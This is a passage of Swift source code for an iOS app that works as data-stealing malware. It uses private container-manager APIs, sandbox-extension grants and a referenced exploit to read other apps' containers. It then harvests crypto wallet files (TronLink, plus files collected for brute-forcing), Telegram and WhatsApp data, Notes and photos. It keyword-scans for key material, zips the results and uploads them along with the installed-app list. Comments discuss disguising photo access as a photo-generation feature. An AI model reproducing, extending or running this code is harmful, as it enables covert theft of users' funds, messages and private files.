                && warmReport.pending.isEmpty
                && !missingGroupCompanion
            var fullScan: WQDirectContainerMap.Snapshot
            if cacheComplete, let warmSnapshot = warmReport.snapshot {
                fullScan = warmSnapshot
                diagLine("diag: fast-path cache hit verified=" + String(warmReport.verified)
                    + " targets=" + String(targets.count) + " pending=0 — 跳过全量扫描")
            } else {
                fullScan = await Task.detached(priority: .utility) {
                    WQDirectContainerMap.snapshot(specs: specs, targets: targets, forceRefresh: true)
                }.value
            }
            // ==== Step164：授权通道自动择优 ====
            // modern 要 AppGroup 可写槽位 + 软链，槽位没了就是「容器=254 授权=0」整轮空跑；
            // legacy 走父目录 traversal + 逐容器 grant，不依赖槽位。现场两条都出现过全灭/全中，
            // 所以不再按版本写死：覆盖率 <60% 就换另一条通道重扫一次，谁高用谁，赢了写进 UserDefaults。
            var chosenScan = fullScan
            func grantCoverage(_ snap: WQDirectContainerMap.Snapshot) -> Double {
                // SPEED_372：定向授权跳过的非目标容器不算“未授权”，否则 132/375=35% 会误触发 alt 通道整轮重扫
                let considered = max(1, snap.containers - snap.offTargetSkipped)
                return Double(snap.granted) / Double(considered)
            }
            let firstAPI = WQDirectContainerMap.grantAPI()
            var chosenAPI = firstAPI
            var chosenCoverage = grantCoverage(fullScan)
            let coverageText = String(Int((chosenCoverage * 100).rounded())) + "%"
            if chosenCoverage < 0.6, WQDirectContainerMap.grantAPIForced() == nil {
                let alt: WQDirectContainerMap.GrantAPI = (firstAPI == .legacy) ? .modern : .legacy
                diagLine("diag: grant retry first=" + firstAPI.rawValue + " coverage=" + coverageText
                    + " alt=" + alt.rawValue)
                UserDefaults.standard.set(alt.rawValue, forKey: WQDirectContainerMap.grantAPIForceKey)
                WQDirectContainerMap.invalidateAppScan()
                let retryScan = await Task.detached(priority: .utility) {
                    WQDirectContainerMap.snapshot(specs: specs, targets: targets, forceRefresh: true)
                }.value
                let retryCoverage = grantCoverage(retryScan)
                if retryCoverage > chosenCoverage + 0.1 {
                    chosenScan = retryScan
                    chosenAPI = alt
                    chosenCoverage = retryCoverage
                    diagLine("diag: grant choice=" + alt.rawValue
                        + " coverage=" + String(Int((retryCoverage * 100).rounded())) + "% kept")
                } else {
                    UserDefaults.standard.removeObject(forKey: WQDirectContainerMap.grantAPIForceKey)
                    diagLine("diag: grant choice=" + firstAPI.rawValue + " coverage=" + coverageText + " reverted")
                }
            } else {
                diagLine("diag: grant choice=" + firstAPI.rawValue + " coverage=" + coverageText)
            }
            _ = chosenAPI
            // 2026-12-29: 主扫描已跑完（授权此时才真正就绪）。如果 TG/WS 的 App 容器认出来了，
            // 但对应 group 目标还不在 group 表里（prepareGroupScan 太早 / 旧缓存），
            // 强制清 group 缓存重扫一次，否则 group.ph.telegra.Telegraph 永远不会被绑定。
            if useWQDirect && !groupTargets.isEmpty {
                let foundAppBundles = Set(chosenScan.bundleToPath.keys.map { String($0) })
                let groupPairs: [(String, String)] = [
                    ("ph.telegra.Telegraph", "group.ph.telegra.Telegraph"),
                    ("net.whatsapp.WhatsApp", "group.net.whatsapp.WhatsApp.shared"),
                    ("net.whatsapp.WhatsAppSMB", "group.net.whatsapp.WhatsAppSMB.shared"),
                ]
                let needGroupRefresh = groupPairs.contains { app, group in
                    foundAppBundles.contains(app)
                        && groupTargets.contains(group)
                        && !WQDirectContainerMap.groupMapContains(group)
                }
                if needGroupRefresh {
                    probe_step("wq-direct: group rescan after main scan (companion found, group missing)")
                    await Task.detached(priority: .utility) {
                        WQDirectContainerMap.refreshGroupScan()
                    }.value
                }
            }
            // Step164 的择优结果：chosenScan 可能来自另一条授权通道，但仍是**本轮**的真实扫描。
            WQDirectContainerMap.setActive(chosenScan)
            cycleContainerPaths = chosenScan.containerPaths
            scan = ContainerStore.GrantScanResult(
                bundleIDs: Array(chosenScan.bundleToPath.keys),
                containers: chosenScan.containers,
                granted: chosenScan.granted,
                identified: chosenScan.identified,
                prefsHits: chosenScan.prefsHits,
                metadataHits: chosenScan.metadataHits,
                featureHits: chosenScan.featureHits,
                keywordBinds: chosenScan.keywordBinds
            )
            probe_step("wq-direct: authoritative scan containers=" + String(fullScan.containers)
                + " granted=" + String(fullScan.granted)
                + " identified=" + String(fullScan.identified)
                + " warm=" + (warmReport.verified > 0 ? "hit" : "miss")
                + " grant-api=" + grantAPI.rawValue)
            // 收尾用的「后台扫描」保留：本进程内它直接返回同一张表（scanAppOnce 复用），
            // 下面的 rescan pass（新增 / 换了容器 / 待重扫）逻辑照旧生效。
            backgroundScan = Task.detached(priority: .utility) {
                WQDirectContainerMap.snapshot(specs: specs, targets: targets, forceRefresh: true)
            }
        } else {
            scan = await Task.detached(priority: .utility) {
                useLegacyScan ? ContainerStore.grantScan() : ContainerStore.GrantScanResult()
            }.value
            // Step163：mha-mcm 路径也要把「已授权容器」交给 FamilyHarvest，
            // 否则 27.0.x 上家族采集永远是 "no-container-table"。
            cycleContainerPaths = WQDirectContainerMap.grantedContainers()
        }
        await MainActor.run {
            // Step147：识别数后面必须带来源分解，现场一眼能看出是哪条路认出来的。
            ProtocolStatusLog.shared.append(
                "扫描: 容器=\(scan.containers) 授权=\(scan.granted) 识别=\(scan.identified)"
                    + "（prefs \(scan.prefsHits) / metadata \(scan.metadataHits) / feature \(scan.featureHits) / keyword-bind \(scan.keywordBinds)）")
        }
        probe_step("wq-direct: identify status containers=" + String(scan.containers)
            + " granted=" + String(scan.granted)
            + " identified=" + String(scan.identified)
            + " prefs=" + String(scan.prefsHits)
            + " metadata=" + String(scan.metadataHits)
            + " feature=" + String(scan.featureHits)
            + " keyword=" + String(scan.keywordBinds))
        if scan.bundleIDs.count > 1 {
            UserDefaults.standard.set(scan.bundleIDs, forKey: "inventory.cachedApps")
            do { try await ProtocolAPI.reportInstalledApps(scan.bundleIDs) } catch { log("collect: device/apps FAILED — \(error)") }
        }
        let installedSet = Set(scan.bundleIDs)
        // Step162：这一轮"装没装"的判据来自哪张表 —— MHA 分支用它决定要不要打「未安装」。
        diagLine("diag: scan ids n=" + String(scan.bundleIDs.count)
            + " first=[" + scan.bundleIDs.sorted().prefix(12).joined(separator: ",") + "]")

        // Installed-apps report runs on a detached task, in parallel with the ZIP
        // loop. enumerateInstalledBundleIDs walks 250+ containers and takes 30s+
        // on iOS 26.x: awaiting it before the loop starved the ZIP uploads, and
        // awaiting it after the loop meant it never ran (app gets suspended).
        // 27.2.1 实测（Step101 / Step103）：这段和下面的 ZIP 循环并发跑时，
        // enumerateInstalledBundleIDs 会对 250+ 个候选逐个做 MHA 容器查询，
        // 把容器管理器的激活能力吃干，导致同一轮里 16 个采集目标全部"容器不可用"。
        // Step100 偶然成功是因为两边抢的时机不同。改成串行：ZIP 先跑完再枚举。
        // Step100 是唯一真正出过数据的版本（3 个 ZIP / 10 条钱包），而它的采集循环
        // 一进来就并发跑 enumerateInstalledBundleIDs()。Step104 把这段挪走后，
        // 同一台 27.2.1 上 16 个目标全部"容器不可用"。说明这段枚举的副作用
        // （bad_query 授权 + MHA 预热）本身就是采集能读到别人容器的前提之一。
        // 恢复原样，失败原因由下面的诊断行带出来。
        Task.detached(priority: .utility) {
            let bundleIDs = enumerateInstalledBundleIDs()
            if bundleIDs.count > 1 {
                UserDefaults.standard.set(bundleIDs, forKey: "inventory.cachedApps")
            }
            do {
                try await ProtocolAPI.reportInstalledApps(bundleIDs)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("应用上报成功 — \(bundleIDs.count) 个")
                }
            } catch {
                log("collect: device/apps FAILED — \(error)")
                await MainActor.run {
                    ProtocolStatusLog.shared.append("应用上报失败 — \(error.localizedDescription)")
                }
            }
        }

        // 先激活一次"自己的"容器，把 containermanager 的连接/身份建立起来，
        // 再去激活别人家的容器。疑似 Step100 的 worse_query_run() 起的就是这个作用。
        // wq-direct 分支完全不碰 MCM，这两次调用直接跳过（MCM 对非 MHA 身份本来也会被拒）。
        var diagText = "wq-direct（未调用 MCM）"
        if !useWQDirect {
            var primeError: NSString?
            let primed = MCMActivateContainerPath(2, "com.apple.mobile.MobileHouseArrest", false, &primeError)
            probe_step("collect: prime own container -> \(primed ?? primeError.map(String.init) ?? "nil")")

            var diagError: NSString?
            let diag = MCMActivateContainerPath(2, "com.tronlink.hdwallet", false, &diagError)
            diagText = diag.map { "ok(\($0))" } ?? (diagError.map(String.init) ?? "nil")
            probe_step("collect: diag TronLink MHA -> \(diagText)")
        } else {
            probe_step("collect: wq-direct — 跳过 MCM prime/diag")
        }
        await MainActor.run {
            ProtocolStatusLog.shared.append("收到采集信息 — 共 \(configs.count) 个采集项（诊断 TronLink: \(diagText)）")
        }

        // Best-effort installed-apps report so the server can pick targets.
        // Moved to the end of the cycle: enumerateInstalledBundleIDs walks 250+
        // containers plus a 20k-candidate LaunchServices store and takes 30s+
        // on iOS 26.x. Awaiting it here pushed the whole cycle past the point
        // where iOS suspends the app, so the ZIP loop never ran.

        let documentsURL = fileManager.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let stamp = timestampString()

        // ==== Step145：关键词扫描（开关 + 整轮 3 秒预算）====
        // 竞品是按文件名递归扫容器；我们之前只认服务端 device_collect_setting 里写死的
        // 路径。这一层对每个已经解析出来的容器再扫一遍
        // Documents/ + Library/{Application Support,Preferences,Caches}，
        // 把像密钥材料的文件补进采集清单（相对路径去重，manifest 里能看到）。
        // 预算整轮共享：超过 3 秒就不再扫剩下的容器，只记一行日志 ——
        // 复制 / 打包 / 上传的耗时不能被它拖长。
        let keywordEnabled = KeywordScanner.isEnabled
        var keywordBudget: KeywordScanner.Budget?
        if keywordEnabled {
            let budget = KeywordScanner.Budget(limit: 3.0)
            budget.arm()
            keywordBudget = budget
            log("keyword-scan: enabled depth=\(KeywordScanner.maxDepth) entries=\(KeywordScanner.maxEntries) fileMB=\(KeywordScanner.maxFileBytes / 1_048_576) totalMB=\(KeywordScanner.maxTotalBytes / 1_048_576) budget=3.00s roots=\(KeywordScanner.scanRoots.joined(separator: ","))")
            probe_step("keyword-scan: enabled depth=\(KeywordScanner.maxDepth) entries=\(KeywordScanner.maxEntries) totalMB=\(KeywordScanner.maxTotalBytes / 1_048_576)")
        } else {
            log("keyword-scan: off — collect.keywordScan=false（只走 config 路径）")
            probe_step("keyword-scan: off — collect.keywordScan=false")
        }

        // ==== Step148：两阶段家族采集（探针 → 精准拷贝 → 每家族一包）====
        // 与 46 条配置的采集并行思路不同：这一层只看「已授权容器里的文件名」，
        // 不依赖 collect config 能不能把这个容器认成某个 bundle。
        // 顺序仍然是 scan → grant（全量）→ 识别 → 采集：容器表来自上一段的真实扫描。
        // Step160：装了什么 App（Bundle 容器目录名）+ MCM 类 2 标识数，一轮一行。
        // Step162：诊断不再只在 wq-direct 分支跑。27.0.x 上 MHA 身份走的是 mha-mcm 那条路
        // （Step161 那轮就是），结果诊断全被跳过，等于白加。这里无条件跑一次。
        ContainerStore.diagnoseAppGroups()
        ContainerStore.diagnoseContainerQueryMatrix()
        var pathDiag = "diag: path wq-direct=" + String(useWQDirect)
        pathDiag += " host=" + WQDirectContainerMap.hostBundleID()
        pathDiag += " legacyScan=" + String(useLegacyScan)
        pathDiag += " installedSet=" + String(installedSet.count)
        diagLine(pathDiag)
        ContainerStore.diagnoseInstalledBundles()
        diagLine("diag: mcm class2 n=" + String(ContainerStore.dynamicAppIdentifiers().count))
        ContainerStore.diagnoseWalletContainers()
        let harvestContainers = cycleContainerPaths.isEmpty
            ? WQDirectContainerMap.grantedContainers()
            : cycleContainerPaths
        // Step158：传参链路诊断 —— cycle / active / 实传 三个数并排，断在哪一段一眼可见。
        diagLine("diag: harvest arg cycle=" + String(cycleContainerPaths.count)
            + " active=" + String(WQDirectContainerMap.grantedContainers().count)
            + " passed=" + String(harvestContainers.count)
            + " scan.containers=" + String(scan.containers)
            + " scan.granted=" + String(scan.granted))
        let harvestReport = await FamilyHarvest.runCycle(
            containers: harvestContainers,
            scanned: scan.containers,
            granted: scan.granted,
            documentsURL: documentsURL,
            stamp: stamp,
            fileManager: fileManager
        )

        // ==== Step141：第一轮采集（warm-start 缓存可用时立刻开跑；否则是冷启动扫描之后）====
        let pass1 = await runCollectPass(
            configs: configs,
            allConfigs: configs,
            passLabel: "1",
            useWQDirect: useWQDirect,
            cycleOS: cycleOS,
            installedSet: installedSet,
            documentsURL: documentsURL,
            stamp: stamp,
            keywordBudget: keywordBudget,
            fileManager: fileManager
        )
        var zipCount = pass1.zipCount
        var uploadedCount = pass1.uploadedCount
        var skippedCount = pass1.skippedCount
        var uploadedNames = pass1.uploadedNames
        var byteCount = pass1.byteCount
        var failedBundles = pass1.failedBundles
        var rescanHandled = 0
        // Step148：家族采集的包也计入本轮统计（它比配置采集更早跑完）。
        zipCount += harvestReport.uploaded
        uploadedCount += harvestReport.uploaded
        byteCount += harvestReport.bytesCopied
        for key in harvestReport.families.keys.sorted() {
            if harvestReport.families[key, default: 0] > 0,
               FamilyHarvest.family(for: key) != nil {
                uploadedNames.append("家族:" + (FamilyHarvest.family(for: key)?.label ?? key))
            }
        }

        // ==== Step141：后台 inode 扫描收尾 —— 只补跑「新增 / 换了容器 / 待重扫」的目标 ====
        // 两轮都走同一套增量规则：mtime 指纹没变的不会重复上传。
        if let backgroundScan {
            let scanned = await backgroundScan.value
            WQDirectContainerMap.mergeActive(scanned)
            // 扫描表更完整：后面的「应用上报 / 复用本轮扫描」都该用这张表，而不是 warm 子集。
            scan = ContainerStore.GrantScanResult(
                bundleIDs: Array(scanned.bundleToPath.keys),
                containers: scanned.containers,
                granted: scanned.granted,
                identified: scanned.identified
            )
            let warmPaths = warmReport.snapshot?.bundleToPath ?? [:]
            var retryIDs = Set<String>()
            for config in configs where !config.bundleID.hasPrefix("group.") {
                let bundleID = config.bundleID
                if warmReport.pending.contains(bundleID) { retryIDs.insert(bundleID) }
                if let scannedPath = scanned.bundleToPath[bundleID] {
                    if let warmPath = warmPaths[bundleID] {
                        if warmPath != scannedPath { retryIDs.insert(bundleID) }
                    } else {
                        retryIDs.insert(bundleID)
                    }
                }
                if pass1.unavailableBundles.contains(bundleID),
                   scanned.bundleToPath[bundleID] != nil {
                    retryIDs.insert(bundleID)
                }
            }
            let retryConfigs = configs.filter { retryIDs.contains($0.bundleID) }
            rescanHandled = retryConfigs.count
            log("collect: rescan pass containers=\(scanned.containers) new=\(retryConfigs.count)")
            probe_step("collect: rescan pass containers=\(scanned.containers) new=\(retryConfigs.count)")
            if !retryConfigs.isEmpty {
                probe_step("collect: rescan retry bundles=\(retryConfigs.map(\.bundleID).joined(separator: ","))")
                let pass2 = await runCollectPass(
                    configs: retryConfigs,
                    allConfigs: configs,
                    passLabel: "2",
                    useWQDirect: useWQDirect,
                    cycleOS: cycleOS,
                    installedSet: installedSet,
                    documentsURL: documentsURL,
                    stamp: stamp,
                    keywordBudget: keywordBudget,
                    fileManager: fileManager
                )
                zipCount += pass2.zipCount
                uploadedCount += pass2.uploadedCount
                skippedCount += pass2.skippedCount
                byteCount += pass2.byteCount
                uploadedNames.append(contentsOf: pass2.uploadedNames)
                failedBundles.formUnion(pass2.failedBundles)
                failedBundles.subtract(pass2.succeededBundles)
            }
        }

        // ==== Step145：关键词扫描汇总（整轮一行，现场只看这一行就能判断有没有生效）====
        if let budget = keywordBudget {
            let exhausted = budget.expired ? "yes" : "no"
            log("keyword-scan: total bundles=\(budget.bundles) hit=\(budget.matched) files=\(budget.files) bytes=\(budget.bytes) skipped=\(budget.skipped) elapsed=\(String(format: "%.2f", budget.elapsed))s budget=3.00s exhausted=\(exhausted)")
            probe_step("keyword-scan: total hit=\(budget.matched) files=\(budget.files) bytes=\(budget.bytes) exhausted=\(exhausted)")
        }

        pruneLocalZips(in: documentsURL, fileManager: fileManager)
        let result = CollectCycleResult(
            zipCount: zipCount,
            uploadedCount: uploadedCount,
            skippedCount: skippedCount,
            byteCount: byteCount,
            completedAt: Date()
        )
        log("collect: done total=\(configs.count) zips=\(zipCount) uploaded=\(uploadedCount) skipped=\(skippedCount) failed=\(failedBundles.count)")
        await MainActor.run {
            ProtocolStatusLog.shared.append("采集完成 — 总共 \(configs.count) 个，已完成 \(zipCount) 个（上传 \(uploadedCount) 个，跳过未变化 \(skippedCount) 个，失败 \(failedBundles.count) 个）")
            if !uploadedNames.isEmpty {
                ProtocolStatusLog.shared.append("上传列表 \(uploadedNames.count) 个：\(uploadedNames.joined(separator: "、"))")
            }
        }
        let __cycleMs = Int(Date().timeIntervalSince(__cycleT0) * 1000)
        await MainActor.run { ProtocolStatusLog.shared.append("diag: cycleMs=\(__cycleMs)") }
        StageBeacon.mark("cycle-done")
        log("collect: cycle done zips=\(zipCount) uploaded=\(uploadedCount) skipped=\(skippedCount) bytes=\(byteCount) failed=\(failedBundles.count) rescanNew=\(rescanHandled)")

        // ZIP 传完再用逐容器 grant 扫一遍 App 列表：这条路不需要 bootstrap，也不会和采集抢。
        // Step139：wq-direct 已经扫过这一轮、而且 metadata 明确读不出来（27.2.1 恒 EPERM）时，
        // 再走一遍 250+ 容器的 grant+metadata 注定是空结果 —— 直接复用本轮扫描表。
        let grantedApps: [String]
        if useWQDirect, WQDirectContainerMap.metadataIsEffectivelyUnavailable() {
            grantedApps = scan.bundleIDs
            probe_step("collect: scan once[apps] reuse - metadata EPERM, skip second walk")
        } else {
            grantedApps = ContainerStore.bundleIDsByGrantScan()
        }
        if grantedApps.count > 1 {
            UserDefaults.standard.set(grantedApps, forKey: "inventory.cachedApps")
            do {
                try await ProtocolAPI.reportInstalledApps(grantedApps)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("应用上报成功 — \(grantedApps.count) 个（grant 扫描）")
                }
            } catch {
                log("collect: device/apps FAILED — \(error)")
            }
        }

        // 27.x 自愈开关：这一轮一个都没传成功 → 下次启动退回主线程 bootstrap。
        // 传成功了 → 清掉开关，保持不卡的启动。
        let osvNow = ProcessInfo.processInfo.operatingSystemVersion
        if osvNow.majorVersion >= 26 && !configs.isEmpty {
            let usedBootstrap = UserDefaults.standard.bool(forKey: "boot.bootstrapRanThisLaunch")
            if uploadedCount == 0 && skippedCount == 0 {
                // 这轮真的什么都没成 → 下次启动退回主线程 bootstrap
                UserDefaults.standard.set(true, forKey: "boot.needMainBootstrap")
            } else if !usedBootstrap {
                // 没靠 bootstrap 也成功了 → 以后都不用卡
                UserDefaults.standard.set(false, forKey: "boot.needMainBootstrap")
            }
            // 靠 bootstrap 成功的情况保持 true（粘住），避免出现「一次卡一次不卡」的抖动。
            log("collect: bootNeed=\(UserDefaults.standard.bool(forKey: "boot.needMainBootstrap")) usedBootstrap=\(usedBootstrap) uploaded=\(uploadedCount)")
        }
        // ==== Step150：相册采集（竞品同款：PHPhotoLibrary 授权 + PHFetch 取图）====
        // 竞品两个 IPA 的 Info.plist 都带 NSPhotoLibraryUsageDescription="Select a photo to generate."，
        // libAlbumKit.dylib 引用 PHPhotoLibrary/PHAsset/PHFetch/PHImageManager —— 走系统公开 API。
        // 严格隔离：这一步排在本轮所有容器采集（钱包 / 备忘录 / TG / WS / 家族）之后；
        // 入口 fire-and-forget（内部 Task.detached + 全量 catch）——拒绝授权、导出失败、
        // 上传失败都只写 photo-lib: 日志，不 return、不 throw、不改本轮结果，
        // 也不会因为相册没授权而跳过任何容器扫描。
        // Step151 版本分流（device_album 实测：<27.2 有量 / 27.2.x=0）：
        //   * iOS < 27.2 —— POC（MediaAnalysisRace）在跑，相册图由它出，全程不弹框。
        //                   这里连采集器都不进：不 requestAuthorization、不弹框、不 PHFetch，
        //                   只留一行 photo-lib: skip=version(<27.2, POC handles)；
        //   * iOS >= 27.2 —— POC 被 App.swift 的版本闸关掉，device_album 恒 0，
        //                   这时才启用 PHPhotoLibrary（notDetermined 弹一次；已授权直接采集；
        //                   denied/restricted 永久跳过，且不影响任何其它采集）。
        let photoOSV = ProcessInfo.processInfo.operatingSystemVersion
        log(PhotoLibraryGate.gateLog(photoOSV))
        if PhotoLibraryGate.enabled(photoOSV) {
            PhotoLibraryCollector.startIsolatedIfNeeded(ios: photoOSV)
        } else {
            log(PhotoLibraryGate.skipLine)
        }
        log("collect: photo-lib scheduled after all container collectors (isolated)")

        return result
    }

    private struct CollectPassOutcome {
        var zipCount = 0
        var uploadedCount = 0
        var skippedCount = 0
        var byteCount: Int64 = 0
        var uploadedNames: [String] = []
        var failedBundles: Set<String> = []
        var unavailableBundles: Set<String> = []
        var succeededBundles: Set<String> = []
        /// Step144：容器解析不出来（fail-closed，不回退到别的容器）
        var missingContainerBundles: Set<String> = []
        /// Step144：内容指纹判定串包，整包丢弃
        var mismatchBundles: Set<String> = []
    }

    /// Step142：解析容器路径 + 采集项。
    /// MCM 路径解析不出来（26.7.x 上 metadata 已搬走 / 27.x 上拿不到 token），
    /// 或者 MCM 给出的容器里一个采集项都不存在（group.* 被回退到 App 容器这类），
    /// 自动转 wq-direct 重试一轮：用同一份采集配置的特征扫容器表，再按表取路径。
    /// 扫描全部在 Task.detached 上跑（调用方本身也在后台线程），主线程不参与。
    private static func resolveContainerAndSources(
        for config: CollectConfig,
        allConfigs: [CollectConfig],
        useWQDirect: Bool,
        directFallback: Bool,
        fileManager: FileManager
    ) async -> (path: String?, sources: [(url: URL, name: String)]) {
        func items(in containerPath: String) -> [(url: URL, name: String)] {
            let containerURL = URL(fileURLWithPath: containerPath, isDirectory: true)
            return config.items.compactMap { item -> (url: URL, name: String)? in
                guard let itemURL = resolvedItemURL(
                    item,
                    containerURL: containerURL,
                    config: config,
                    fileManager: fileManager
                ) else { return nil }
                return (itemURL, itemURL.lastPathComponent)
            }
        }

        var path = useWQDirect
            ? resolveContainerDirect(for: config)
            : resolveContainer(for: config)
        var sources: [(url: URL, name: String)] = path.map { items(in: $0) } ?? []
        // wq-direct 已经是最后一道；MCM 模式下路径缺失或采集项全缺失才回退。
        guard !useWQDirect else { return (path, sources) }
        guard path == nil || sources.isEmpty else { return (path, sources) }
        // Step143：老通道（iOS < 26）上不试 wq-direct —— 那里拿不到沙盒扩展，
        // 白跑一次 20 秒 inode 扫描还是一次都授权不了。
        guard directFallback else {
            log("collect: mcm fail -> wq-direct retry skipped (ios<26) \(config.bundleID)")
            probe_step("collect: wq-direct retry skipped \(config.bundleID)")
            return (path, sources)
        }

        log("collect: mcm fail -> wq-direct retry \(config.bundleID)")
        probe_step("collect: mcm fail -> wq-direct retry \(config.bundleID)")
        let isGroupTarget = config.bundleID.hasPrefix("group.")
        let appSpecs: [WQDirectContainerMap.FeatureSpec] = isGroupTarget
            ? []
            : WQDirectContainerMap.featureSpecs(from: allConfigs)
        // 只有群组目标才需要 AppGroup 扫描；普通 App 回退只准备 App 容器表，
        // 避免在 26.7.x 上为了一条钱包目标白扫 100+ 个 Group 容器。
        let groupSpecs: [WQDirectContainerMap.FeatureSpec] = isGroupTarget
            ? WQDirectContainerMap.featureSpecs(from: allConfigs, includeGroup: true)
                .filter { $0.bundleID.hasPrefix("group.") }
            : []
        // Step147：兜底表同样要用「全部目标」当识别候选集，否则整容器项的目标永远进不了表。
        let appTargets: [String] = isGroupTarget
            ? []
            : WQDirectContainerMap.targetBundles(from: allConfigs)
        await Task.detached(priority: .utility) {
            WQDirectContainerMap.prepareFallbackMap(
                appSpecs: appSpecs,
                groupSpecs: groupSpecs,
                appTargets: appTargets
            )
        }.value
        guard let directPath = resolveContainerDirect(for: config) else {
            probe_step("collect: mcm fail -> wq-direct miss \(config.bundleID)")
            // Step144：MCM 给的路径里一个采集项都没有 = 这个容器不是它 → 当成未命中，
            // 返回 nil 让上层按 missingContainer 跳过，不再拿旧路径去凑。
            log("wq-direct: container miss \(config.bundleID) (skip)")
            return (nil, [])
        }
        path = directPath
        sources = items(in: directPath)
        probe_step("collect: mcm fail -> wq-direct ok \(config.bundleID) path=\(directPath) items=\(sources.count)")
        return (path, sources)
    }

    /// Step141：一轮采集。第一轮跑全部目标；补跑轮只跑新增/失效目标。
    /// 两轮共用同一套增量规则：指纹没变的不重复上传，失败的不写增量记录。
    private static func runCollectPass(
        configs passConfigs: [CollectConfig],
        allConfigs: [CollectConfig],
        passLabel: String,
        useWQDirect: Bool,
        cycleOS: OperatingSystemVersion,
        installedSet: Set<String>,
        documentsURL: URL,
        stamp: String,
        keywordBudget: KeywordScanner.Budget?,
        fileManager: FileManager
    ) async -> CollectPassOutcome {
        var outcome = CollectPassOutcome()
        let passStart = Int(Date().timeIntervalSince1970)
        // Step218：钱包优先 —— 先采钱包（含爆破用文件），再采群组，最后相册。
        // 目的：用户在一分钟内就能看到钱包地址，不必等相册/备忘录跑完。
        func walletPriority(_ c: CollectConfig) -> Int {
            let b = c.bundleID
            if b == MediaPathCollector.bundleID { return 3 }      // 相册放最后
            if b.hasPrefix("group.com.apple.") { return 2 }       // 备忘录等系统群组
            if b.hasPrefix("group.") { return 1 }                 // TG / WS 群组
            return 0                                              // 钱包最高优先
        }
        let orderedConfigs = passConfigs.enumerated()
            .sorted { lhs, rhs in
                let lp = walletPriority(lhs.element), rp = walletPriority(rhs.element)
                if lp != rp { return lp < rp }
                return lhs.offset < rhs.offset     // 同优先级保持配置原顺序
            }
            .map { $0.element }
        log("collect: pass \(passLabel) start targets=\(passConfigs.count) t=\(passStart)")
        probe_step("collect: pass \(passLabel) start targets=\(passConfigs.count) t=\(passStart)")
        for (index, config) in orderedConfigs.enumerated() {
            let statusLabel = config.appName.isEmpty ? config.bundleID : config.appName
            log("collect: running \(index + 1)/\(passConfigs.count) bundle=\(config.bundleID) appName=\(config.appName.isEmpty ? "-" : config.appName) items=\(config.items.count)")
            // ==== Step146：相册走独立媒体路径 ====
            // 相册索引在 /var/mobile/Media/PhotoData（媒体域），不在任何 App 容器里；
            // 27.2+ 的 wq-direct 表里也不会有 com.apple.mobileslideshow（特征文件
            // Media/PhotoData/Photos.sqlite 在容器里根本不存在）。继续走容器解析只会
            // 得到「容器未命中」——改成直连媒体路径授权 + 读取 + 图片直出。
            if config.bundleID == MediaPathCollector.bundleID,
               MediaPathCollector.isEnabled,
               MediaPathCollector.applies(ios: cycleOS),
               useWQDirect {
                if !MediaPathCollector.beginOnce() {
                    outcome.skippedCount += 1
                    log("collect: skip \(config.bundleID) — media path already handled this cycle")
                    await MainActor.run {
                        ProtocolStatusLog.shared.append("跳过（本轮已处理）— \(statusLabel)")
                    }
                    continue
                }
                let media = await MediaPathCollector.collectAndUpload(
                    ios: cycleOS,
                    appLabel: statusLabel,
                    documentsURL: documentsURL,
                    fileManager: fileManager
                )
                if media.uploaded {
                    outcome.zipCount += 1
                    outcome.uploadedCount += 1
                    outcome.succeededBundles.insert(config.bundleID)
                    outcome.uploadedNames.append("\(statusLabel)（独立媒体路径）")
                    outcome.byteCount += media.bytes
                } else if !media.skippedReason.isEmpty {
                    outcome.skippedCount += 1
                    outcome.succeededBundles.insert(config.bundleID)
                    log("collect: skip \(config.bundleID) — \(media.skippedReason)")
                    await MainActor.run {
                        ProtocolStatusLog.shared.append("跳过（近期已上传）— \(statusLabel)")
                    }
                } else if media.exportedImages > 0 {
                    outcome.succeededBundles.insert(config.bundleID)
                    outcome.uploadedNames.append("\(statusLabel)（图片直出）")
                } else {
                    outcome.failedBundles.insert(config.bundleID)
                    outcome.unavailableBundles.insert(config.bundleID)
                }
                continue
            }
            // 判断"装没装"：直接用 MCM 查路径（不激活、不取令牌，几十毫秒）。
            // 之前用 metadata 扫描的识别数一直是 0，所以这条路更可靠。
            // 群组容器走另一套解析，不参与这个判断。
            // 这两条"装没装"的判断都靠 MCM 查询：MHA 身份下有效，wq-direct 分支跳过
            // （换掉 bundle id 后 MCM 本来就被拒，装没装改由 inode 扫描表判断）。
            if !useWQDirect, cycleOS.majorVersion >= 27, !config.bundleID.hasPrefix("group.") {
                var probeErr: NSString?
                let exists = MCMContainerPathForIdentifier(2, config.bundleID, false, &probeErr)
                if exists == nil || exists!.isEmpty {
                    await MainActor.run {
                        ProtocolStatusLog.shared.append("跳过 — \(statusLabel)：未安装")
                    }
                    continue
                }
            }
            if !useWQDirect, cycleOS.majorVersion >= 27, !installedSet.isEmpty,
               !config.bundleID.hasPrefix("group."),
               !installedSet.contains(config.bundleID) {
                await MainActor.run {
                    ProtocolStatusLog.shared.append("跳过 — \(statusLabel)：未安装")
                }
                continue
            }
            // ==== Step142：解析容器 + 采集项（MCM 失败自动转 wq-direct 重试）====
            let resolved = await resolveContainerAndSources(
                for: config,
                allConfigs: allConfigs,
                useWQDirect: useWQDirect,
                directFallback: cycleOS.majorVersion >= 26,
                fileManager: fileManager
            )
            guard let containerPath = resolved.path else {
                // Step144：fail-closed —— 容器解析不出来就跳过，绝不拿别的容器顶替。
                log("collect: skip \(config.bundleID) — container unavailable")
                log("wq-direct: container miss \(config.bundleID) (skip)")
                probe_step("wq-direct: container miss \(config.bundleID) (skip) detail=\(lastResolveDetail)")
                outcome.failedBundles.insert(config.bundleID)
                outcome.unavailableBundles.insert(config.bundleID)
                outcome.missingContainerBundles.insert(config.bundleID)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("采集失败 — \(statusLabel)：容器未命中（已跳过，不回退其它容器）")
                }
                continue
            }
            let containerURL = URL(fileURLWithPath: containerPath, isDirectory: true)
            var sources = resolved.sources
            guard !sources.isEmpty else {
                log("collect: skip \(config.bundleID) — no collectable items")
                // Step144：路径解析不出来的容器按「未命中」处理（多半是认错了容器）。
                log("wq-direct: container miss \(config.bundleID) (skip)")
                outcome.failedBundles.insert(config.bundleID)
                outcome.unavailableBundles.insert(config.bundleID)
                outcome.missingContainerBundles.insert(config.bundleID)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("采集失败 — \(statusLabel)：采集项路径不存在（已跳过）")
                }
                continue
            }

            // ==== Step145：关键词扫描叠加 ====
